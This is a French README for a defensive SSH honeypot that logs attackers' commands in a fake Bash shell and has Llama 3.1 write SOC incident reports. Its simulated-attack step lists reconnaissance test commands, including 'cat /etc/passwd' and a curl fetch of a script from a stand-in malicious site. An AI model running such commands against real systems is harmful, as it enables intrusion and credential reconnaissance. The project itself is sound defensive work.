# Honeypot SSH Intelligent avec IA : Du Piège à l'Analyse Llama 3.1

Ce projet est un prototype fonctionnel de serveur piège (Honeypot) SSH et d'analyse automatisée de menaces, développé de A à Z.

Il simule un environnement vulnérable à l'aide de **Paramiko**, piège les attaquants dans un faux shell interactif, et envoie la totalité des commandes capturées à l'IA **Groq (Llama 3.1)** pour générer un rapport d'incident SOC structuré et en temps réel.

---

## 🚀 Notre Parcours : Comment nous avons construit ce projet

Ce projet est le résultat d'un processus de développement complet, étape par étape :

### 1. Mise en place du Laboratoire
Nous avons configuré un environnement de test local sur **Ubuntu Desktop** pour simuler le comportement d'un hôte cible exposé sur le réseau.

### 2. Développement du Honeypot SSH (Paramiko)
Nous avons écrit le script Python `honeypot_ia.py`. En utilisant la bibliothèque **Paramiko**, nous avons créé un serveur SSH personnalisé écoutant sur le port `2222`. Il accepte toutes les tentatives d'authentification pour inciter l'attaquant à poursuivre et émule un faux shell Bash Ubuntu enregistrant toutes les commandes saisies.

### 3. Intégration de l'Intelligence Artificielle (Groq)
C'est le cœur de l'automatisation. Nous avons intégré l'API de Groq pour utiliser le modèle **Llama 3.1**. Dès que l'attaquant ferme sa session (`exit`), le script transmet la séquence de commandes à l'IA avec un prompt spécifique : *"Agis comme un analyste SOC Senior"*. L'IA répond en générant un rapport qualitatif d'évaluation de menace.

### 4. Test et Validation
Nous avons lancé une simulation d'intrusion locale. Le script a parfaitement capturé la tentative de reconnaissance (`whoami`, `cat /etc/passwd`, `curl`), et l'IA a généré un rapport précis identifiant le profil (Script Kiddie / Bot), l'intention et les mesures de mitigation à prendre.

### 5. Publication et Sécurisation (GitHub)
Enfin, nous avons publié le projet sur GitHub en prenant soin d'exclure la clé privée RSA d'hôte (`server.key`) via un fichier `.gitignore`, de masquer notre clé API via une variable d'environnement, et de configurer notre authentification via un **Personal Access Token Fine-Grained**.

---

## 🛠️ Installation & Utilisation

### Dépendances, Lancement & Commandes Git

```bash
# 1. Installation des dépendances Python
pip3 install paramiko groq --break-system-packages

# 2. Génération de la clé d'hôte SSH RSA
ssh-keygen -t rsa -b 2048 -f server.key -N ""

# 3. Masquage de la clé SSH pour Git
echo "server.key" > .gitignore

# 4. Lancement du serveur Honeypot avec la clé Groq
GROQ_API_KEY="votre_cle_groq" python3 honeypot_ia.py

# 5. Simulation de l'attaque depuis un autre terminal
ssh admin@127.0.0.1 -p 2222

# Commandes de test à exécuter dans le faux shell :
# whoami
# cat /etc/passwd
# curl [http://malicious-site.com/script.sh](http://malicious-site.com/script.sh)
# exit

# 6. Configuration de l'identité et publication sur GitHub
git config --global user.name "Cyros-code"
git config --global user.email "votre_email_github@exemple.com"

git init
git add honeypot_ia.py .gitignore
git commit -m "Initial commit - Honeypot SSH Intelligent avec IA"
git branch -M main
git remote add origin [https://github.com/Cyros-code/Honey-pot-ia-.git](https://github.com/Cyros-code/Honey-pot-ia-.git)
git push -u origin main
